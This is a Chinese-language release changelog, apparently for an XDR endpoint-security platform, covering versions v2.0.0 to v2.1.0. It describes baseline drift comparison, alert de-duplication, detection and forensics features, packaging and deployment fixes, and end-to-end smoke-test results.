- 基线比对整体搬到服务端：新增 `POST /api/v1/baselines/snapshot/{agentId}/{type}`（Agent 上报全量快照，服务端比对并落库）、`GET /api/v1/baselines/active/{agentId}`（Agent 查询生效基线类型）、`GET /api/v1/baselines/diffs/{agentId}`（偏差趋势与 Visual Diff）。比对键只在 `BaselineService.buildItemKey` 一处维护，避免两端规则漂移造成「永久全量偏差」。
- 新增 `baseline_diff` 表与 `BaselineDiffMapper`，记录每次比对的 added/removed/modified 与明细 JSON；`getBaselineStats` 改为真实统计（生效基线数、近 7 天偏差、按类型分布、最近一次比对），安全评分不再恒为 0。
- 修正 PORT 类型比对键：由 `port|protocol|processName` 改为 `port|protocol`，否则同一端口换进程会被算成「新增 + 缺失」两条偏差。
- 基线偏差告警加 30 分钟同 Agent 同类型冷却，并新增 `ThreatServiceClient` 向威胁服务投递 `BASELINE_DIFF` 事件。

**后端 · 检测与告警**
- 威胁服务新增 `ALERT` 事件处理：`generateRuntimeAlert()` 按 `severity` 定级、事件类型映射为 `SUSPICIOUS_COMMAND` / `RANSOMWARE` / `FILELESS` 等，同 Agent 同标题 5 分钟内只落一条告警，避免 PowerShell 4104 之类的高频事件灌满告警台。
- 修复 `generateBaselineAlert()` 读取外层 map 取不到嵌套 `totalDiff` 的问题（Agent 真实上报的基线事件此前永远不会建告警）。
- 修复 asset-service 调用基线统计的路径单复数错误（`/baseline/stats` → `/baselines/stats`），此前返回 404 只留一行 `NoResourceFoundException`。

**后端 · 网关**
- Agent-only 路径新增基线快照与生效基线查询；修复 `agentIdMatchesPath` 的路径段下标错位（`segments[4]` 实际取到字面量 `snapshot`），该缺陷会让 Agent 的基线回调恒定返回 403。

**后端 · 升级包**
- 上传即计算 SHA-256：`upgrade_package.checksum` 为 NOT NULL，改为先生成主键、写盘算哈希再入库，落库失败时清理孤儿文件。
- 新增下载接口（响应头回传 `X-Checksum-SHA256`）、重新校验接口、按百分比灰度下发并跳过重复任务；上传大小上限 512MB，存放路径可配。

**Agent**
- 新增 `BaselineReporter`：启动拉取生效基线类型，采集后按类型归一化上报全量快照，md5 去重 + `min_report_interval` 节流，服务端无生效基线时静默跳过。
- 修复 `main()` 的 `global` 声明漏掉 `baseline_reporter`，导致上报器实例被赋成局部变量、模块级始终为 `None`，基线闭环在真实运行中从未触发。
- 命令监控重写：4688 事件改用 XML 解析 `Data[@Name]`（不再字符串切分）、规则外置为 `agent/rules/command_rules.yaml`（17 条，带等级与 MITRE）、取最高命中等级并按 `detector.command.min_level` 过滤、60 秒同命令去重；Linux 侧 auditd 按 a0..aN 还原命令行。
- 报警统一分级：`detector.alert.min_level` 以下的检测结果只写本地日志不推送，避免低危噪音。
- 勒索诱饵：监控目录可配（`detector.ransomware.watch_dir`，缺失时回落 `~/Documents`）、新增 `on_moved`、已存在诱饵不覆盖。
- 取证补齐两个空分支：注册表自启动（Run/RunOnce 含 WOW6432Node、Winlogon、IFEO Debugger）与 WMI 持久化订阅（`__EventFilter` + `CommandLineEventConsumer`）。
- 统一子进程输出解码（`agent/core/procutil.py`，UTF-8 → 本地代码页 → GBK 回退）：修复 `ipconfig` / `wevtutil` / `net user` 等命令在中文 Windows 上按 UTF-8 解码时后台线程抛 `UnicodeDecodeError`、整段采集结果丢失且只留一个无上下文 Traceback 的问题。
- 补传队列先清理超过 `comm.cache_days` 的陈旧事件，避免把几个月前的事件重放到服务端时间线上。

**前端**
- 基线页接真实数据：统计卡片、状态标签补 `PENDING_REVIEW` / `INACTIVE`、新增 SOFTWARE 类型、行点击联动统计与最近比对、明细对话框、批量学习、按类型渲染差异项。
- 升级页接真实接口：包列表（平台/架构/大小）、校验、灰度下发、任务列表与状态筛选、上传对话框。
- 修正基线接口路径（`/learn`、`/approve`）与升级接口参数形态。

**文档与运维**
- 新增 `docs/operations_guide.md`：项目结构、端口清单、环境依赖实测版本、基础设施启动、初始化 SQL、账号口令、构建/启停/冒烟/日志/备份恢复、常用 SQL、故障排查表与版本发布规范（取代已过期的 `docs/deployment_and_operations.md`）。

**发布包与 Agent 打包**
- 新增 `xdr-release-v2.1.0/`：`frontend/`（Vite 产物）、`backend/`（8 个 JAR + Dockerfile + compose + init-sql）、`agent/`（`xdr-agent-win.exe` + `config.yaml`）、`nginx.conf`、`deploy.sh`、`部署说明.md`。沿用 v1.0/v1.1 约定，发布目录不纳入 Git。
- 打包修复：PyInstaller 默认按 PATH 抓 OpenSSL，实际抓到 PortableGit 的 3.5.7，与 cryptography 42 冲突导致 exe 一启动就 `legacy provider 加载失败` → `ssl` 无可用加密套件、连 HTTP 都发不出。spec 改为显式绑定构建机 Python 自带的 `libssl/libcrypto`。
- 打包修复：`datas` 补上 `agent/rules/command_rules.yaml`，否则 exe 里 17 条命令规则为空。
- 打包最小化：excludes 剔除 GUI/科学计算/测试工具链（numpy、pandas、matplotlib、Qt、jupyter 等），单文件 25MB；**tkinter 必须保留**（首次注册要弹用户信息采集窗口，排掉会导致新终端采集不到使用人信息）。
- `docker-compose` 修正：发布包内 JAR 挂载改为 `./xxx.jar`（原 `../../xdr-server/.../target/` 是开发路径）；upgrade-service 增加 `XDR_UPGRADE_PATH` 与 `./upgrade-files` 卷，避免容器重建丢升级包。
- `nginx.conf` 重写：`client_max_body_size 600m`（升级包上限 512MB，默认 1MB 会 413）、放宽代理超时、补 gzip 与 SPA 回退、反代指向 `127.0.0.1:8000`。
- `xdr-agent/config.yaml` 清空 `agent_id`（原来带着测试机的 ID，复制到其他终端会互相顶替），发布包内日志级别降为 INFO。

**测试**
- `scripts/smoke_e2e.py` 扩展为 10 步 29 项：登录与鉴权、Agent 注册、心跳与资产、事件与告警、指令通道、基线闭环（导入 → 审核 → 快照 → 落库 → 统计 → 记录查询）、实时 ALERT 告警、升级包上传/校验/灰度下发，实测 **29/29 通过**。
- 真实 Agent 联跑验证：注册 → 心跳 → 采集 → 基线快照上报（177 新增 / 1 修改）→ 数据库落库 → 告警生成，全链路无异常。

## v2.0.2（2026-12-02）打通真实数据库环境、端到端冒烟全绿

**后端**
- 数据源主机与端口参数化：7 个服务统一为 `jdbc:mysql://${XDR_DB_HOST:localhost}:${XDR_DB_PORT:3306}/...`。本机 3306 被其他 MySQL 占用（口令不同）时，改 `XDR_DB_PORT` 即可指向容器实例，无需改代码。
- 修复基线偏差告警不生成：`generateBaselineAlert()` 原先读取外层事件 map，而 `totalDiff` 位于嵌套 `eventData` 中，导致 Agent 真实上报的基线事件永远不会建告警；改为读取嵌套数据并补空值判断。

**脚本与部署**
- `service-map.ps1` 增加数据库/Redis 地址解析；`start-backend.ps1` 启动前做 TCP 预检，库不可达时快速失败并给出 3307 容器方案，不再等到登录时才冒 500。
- `docker-compose.yml`：MySQL/Redis 宿主端口可配置（`XDR_DB_PORT` / `XDR_REDIS_PORT`）；容器内改为注入 `XDR_DB_HOST=xdr-mysql`，不再整条覆盖 `SPRING_DATASOURCE_URL`（会丢掉 `allowPublicKeyRetrieval`，MySQL 8 下可能连不上）；初始化只挂 `init.sql`，`remediation_init.sql` 是非幂等 `ALTER`，重复执行会让容器初始化失败。

**测试**
- 冒烟用例对齐事件契约：`BASELINE_DIFF` 需携带 `totalDiff > 0`。
- 使用容器 MySQL 8.0（3307）+ Redis 7 实测：7 个库 16 张表导入成功，8 个服务全部就绪，冒烟 **14/14 通过**。

## v2.0.1（2026-12-02）配置与端口统一、Agent 配置生效

**后端**
- 统一服务间地址为 8001–8007，修正 `BaselineServiceClient`、`ThreatServiceClient`、`AssetServiceClient`、`AssetService`、`AlertService` 中写死的 `808x` 默认值（此前服务间调用全部打到空端口）。
- 各服务 `application.yml` 新增 `xdr.services.*` 配置段，支持 `XDR_ASSET_URL` / `XDR_THREAT_URL` / `XDR_BASELINE_URL` / `XDR_POLICY_URL` 环境变量覆盖。
- 网关路由改为可配置：默认 `http://localhost:800x`，容器部署用 `XDR_*_URI` 覆盖，本地不再依赖 `auth-service` 等主机名解析。
- 数据源账号密码改为 `${SPRING_DATASOURCE_USERNAME:root}` / `${SPRING_DATASOURCE_PASSWORD:password}`，避免本机密码不同导致全线 500。
- `deploy/backend/docker-compose.yml` 补齐上述环境变量，容器内仍按服务名寻址。

**脚本**
- 新增 `scripts/service-map.ps1`，作为端口与模块清单的唯一来源。
- `start-backend.ps1` / `stop-backend.ps1` / `build-backend.ps1` 改为按脚本位置推导项目根目录（不再写死旧路径 `e:\project\xdr-test`），端口取 8000–8007，网关最后启动。
- 兼容 PowerShell 5.1：脚本使用 UTF-8 BOM；启动前清理大小写重复的代理环境变量，避免 `Start-Process` 抛“已添加项”。

**Agent**
- `config.yaml` 真正生效：采集、心跳、指令轮询、补传、深度取证周期分别读取 `collector.asset_interval`、`heartbeat.interval`、`agent.command_interval`、`comm.flush_interval`、`collector.forensic_interval`。
- `comm.retry_times`、`comm.retry_delay`、`comm.compress`、`comm.cache_days` 接入通信层；失败重试区分 4xx 与网络错误。
- 新增 `validate_config()` 启动自检：`server_url` 缺失或缺少协议头直接退出，其余问题输出告警。

**测试**
- 新增 `scripts/smoke_e2e.py`：登录 → 未授权校验 → Agent 注册 → 心跳 → 事件上报 → 告警检索 → 指令拉取与回执，失败返回非 0。
- `mvn package` 全模块通过；`JwtUtilTest`、`AuthServiceTest` 共 5 个用例通过。
- 集群实测：8 个服务全部在 8000–8007 就绪；未授权访问返回 401；Agent 注册返回 200 并签发令牌；Agent 令牌访问管理端返回 403。

## v2.0.0（2026-12-02）Agent 轻量凭证与断网续传

**后端**
- `JwtUtil` 区分 `USER` / `AGENT` / `REFRESH` 三类令牌，Agent 令牌有效期 30 天。
- 注册接口签发 `tokenType=AGENT` 的 JWT；网关白名单收敛为登录、刷新、注册三条，按路径分流 Agent-only 与管理端接口，清理并重写身份头。
- 心跳、事件改用网关注入的 `X-Agent-Id`；指令状态更新校验归属。
- 拓扑改为读取 asset-service 本地资产快照，不再调用不存在的 threat 接口。

**Agent**
- Agent 保存 JWT 到本地 `.agent_token`（不入版本库），请求自动带 Bearer，401 时限频重注册并重试一次。
- `flush_cache()` 接入调度并加互斥，支持断网补传。

**安全清理**
- 移除登录密码调试日志；`.secret` 从 Git 索引移除并忽略；`__pycache__` 停止跟踪；JWT secret 支持 `JWT_SECRET` 覆盖。
